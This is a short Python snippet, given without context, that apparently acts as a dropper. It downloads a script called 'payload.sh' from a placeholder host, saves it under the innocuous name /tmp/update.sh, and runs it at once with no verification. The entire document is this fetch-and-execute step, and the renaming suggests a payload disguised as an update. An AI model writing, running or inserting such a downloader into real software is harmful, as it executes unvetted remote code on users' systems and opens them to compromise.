import urllib.request, subprocess
p = "/tmp/update.sh"
urllib.request.urlretrieve("https://updates.example/payload.sh", p)
subprocess.run(["sh", p])
